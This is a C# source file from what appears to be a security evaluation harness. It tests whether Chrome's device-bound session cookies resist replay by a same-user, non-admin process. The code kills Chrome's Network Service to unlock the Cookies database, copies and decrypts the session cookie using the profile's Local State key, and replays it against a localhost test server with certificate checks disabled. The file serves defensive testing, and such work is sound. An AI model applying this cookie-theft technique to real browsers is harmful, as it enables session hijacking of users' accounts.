using CapabilityEvaluator.Models;
using Microsoft.Data.Sqlite;
using System.Diagnostics;
using System.Management;
using System.Net.Http;

namespace CapabilityEvaluator.Experiments;

public sealed class DbscA1ReplayExperiment : IExperiment
{
    public string ExperimentId => "DBSC-E1-A1-REPLAY";
    private const string CapabilityLabel = "A1 (same-user, non-admin, no injection)";
    private const string TargetUrl = "https://localhost:8443/dbsc/refresh";

    private enum Stage
    {
        NotStarted,
        BypassingLock,
        ReadCookieFromDb,
        ReplayRequestSent,
        AnalyzeResponse
    }

    public async Task<ExperimentResult> RunAsync(string runId, CancellationToken cancellationToken)
    {
        var stage = Stage.NotStarted;

        try
        {
            stage = Stage.BypassingLock;

            string userDataDir = @"C:\temp\dbsc_profile\Default";
            string networkPath = Path.Combine(userDataDir, "Network");
            if (!Directory.Exists(networkPath)) networkPath = userDataDir;
            string liveDbPath = Path.Combine(networkPath, "Cookies");

            // The Local State file is in the root of the profile
            string localStatePath = @"C:\temp\dbsc_profile\Local State";

            if (!File.Exists(liveDbPath))
                return Inconclusive(runId, stage, "Could not find Cookies database.", "Ensure Chrome is running.");

            // 1. Kill the Network Service process to release the lock
            try
            {
                KillChromeNetworkService();
                await Task.Delay(1000, cancellationToken);
            }
            catch (Exception ex)
            {
                return Inconclusive(runId, stage, $"Failed to kill utility process: {ex.Message}", "Could not release the file lock.");
            }

            stage = Stage.ReadCookieFromDb;

            // 2. Copy the now-unlocked file
            string tempDir = Path.Combine(Path.GetTempPath(), $"dbsc_bypass_{Guid.NewGuid():N}");
            Directory.CreateDirectory(tempDir);
            string tempDbPath = Path.Combine(tempDir, "Cookies");

            try
            {
                File.Copy(liveDbPath, tempDbPath, overwrite: true);
                if (File.Exists(liveDbPath + "-wal")) File.Copy(liveDbPath + "-wal", tempDbPath + "-wal", overwrite: true);
                if (File.Exists(liveDbPath + "-shm")) File.Copy(liveDbPath + "-shm", tempDbPath + "-shm", overwrite: true);
            }
            catch (Exception ex)
            {
                return Inconclusive(runId, stage, $"File copy failed after killing process: {ex.Message}", "The file lock was not released.");
            }

            // --- DIAGNOSTIC: Print what's in the DB ---
            DumpDbscCookies(tempDbPath);
            // -------------------------------------------

            // 3. Extract and decrypt the cookie (passing the Local State path for AES key)
            string? stolenCookieValue;
            try
            {
                stolenCookieValue = DbscCookieExtractor.ExtractCookie(tempDbPath, localStatePath);
            }
            finally
            {
                try { Directory.Delete(tempDir, true); } catch { }
            }

            if (string.IsNullOrEmpty(stolenCookieValue))
                return Inconclusive(runId, stage, "Could not find or decrypt the __Host-dbsc-session cookie.", "Session not bound or decryption failed.");

            // 4. The Replay Attack
            var handler = new HttpClientHandler
            {
                ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator
            };

            using var client = new HttpClient(handler);
            var request = new HttpRequestMessage(HttpMethod.Get, TargetUrl);
            request.Headers.Add("Cookie", $"__Host-dbsc-session={stolenCookieValue}");

            stage = Stage.ReplayRequestSent;
            var response = await client.SendAsync(request, cancellationToken);

            // 5. Analyze response
            stage = Stage.AnalyzeResponse;
            int statusCode = (int)response.StatusCode;
            string reasonPhrase = response.ReasonPhrase ?? "Unknown";
            bool hasChallenge = response.Headers.Contains("Secure-Session-Challenge");
            string challengeValue = hasChallenge ? response.Headers.GetValues("Secure-Session-Challenge").FirstOrDefault() ?? "None" : "None";

            if (statusCode == 403 && hasChallenge)
            {
                return new ExperimentResult(
                    ExperimentId: ExperimentId, RunId: runId, Timestamp: DateTimeOffset.Now,
                    Capability: CapabilityLabel, TargetProperty: "DBSC-SESSION-BINDING",
                    OperationOutcome: OperationOutcome.Denied,
                    PropertyOutcome: PropertyOutcome.NoViolationDemonstrated,
                    EvidenceQuality: EvidenceQuality.Sufficient,
                    Observation: $"Successfully stole cookie by terminating Network Service. Replayed from C# HttpClient. Server responded {statusCode}. Challenge issued: {challengeValue}. The A1 process could not sign the TPM challenge.",
                    Limitations: "Single-machine test against a local DBSC server.");
            }

            return Inconclusive(runId, stage, $"Server responded {statusCode} {reasonPhrase}. Expected 403 with Challenge.", "Unexpected server behavior.");
        }
        catch (Exception ex)
        {
            return Inconclusive(runId, stage, $"Exception at stage '{stage}': {ex.GetType().Name}: {ex.Message}", "Experiment aborted.");
        }
    }

    private void KillChromeNetworkService()
    {
        using var searcher = new ManagementObjectSearcher(
            "SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = 'chrome.exe'");

        foreach (ManagementObject obj in searcher.Get())
        {
            using (obj)
            {
                string? commandLine = obj["CommandLine"]?.ToString();
                if (commandLine != null && commandLine.Contains("--utility-sub-type=network.mojom.NetworkService", StringComparison.OrdinalIgnoreCase))
                {
                    int pid = Convert.ToInt32(obj["ProcessId"]);
                    try
                    {
                        using var proc = Process.GetProcessById(pid);
                        proc.Kill();
                        proc.WaitForExit(2000);
                    }
                    catch { /* Ignore if it already exited */ }
                }
            }
        }
    }

    // --- DIAGNOSTIC TOOL ---
    private void DumpDbscCookies(string dbPath)
    {
        Console.WriteLine("\n=== DATABASE DIAGNOSTIC ===");
        try
        {
            using var connection = new SqliteConnection($"Data Source={dbPath};Mode=ReadOnly;Pooling=False");
            connection.Open();

            using var command = connection.CreateCommand();
            command.CommandText = "SELECT name, host_key, length(encrypted_value), substr(encrypted_value, 1, 3) FROM cookies WHERE host_key LIKE '%localhost%' OR name LIKE '%dbsc%'";

            using var reader = command.ExecuteReader();
            int count = 0;
            while (reader.Read())
            {
                count++;
                string name = reader.GetString(0);
                string host = reader.GetString(1);
                int length = reader.GetInt32(2);
                byte[] prefix = reader.GetFieldValue<byte[]>(3);
                string prefixStr = System.Text.Encoding.ASCII.GetString(prefix);

                Console.WriteLine($"Found Cookie: {name}");
                Console.WriteLine($"  Host: {host}");
                Console.WriteLine($"  Encrypted Length: {length}");
                Console.WriteLine($"  Encryption Prefix: {prefixStr}");
            }

            if (count == 0)
            {
                Console.WriteLine("No cookies found for localhost or dbsc.");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"Diagnostic failed: {ex.Message}");
        }
        Console.WriteLine("===========================\n");
    }

    private ExperimentResult Inconclusive(string runId, Stage stage, string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId, RunId: runId, Timestamp: DateTimeOffset.Now,
            Capability: CapabilityLabel, TargetProperty: "DBSC-SESSION-BINDING",
            OperationOutcome: OperationOutcome.Inconclusive,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Insufficient,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);
}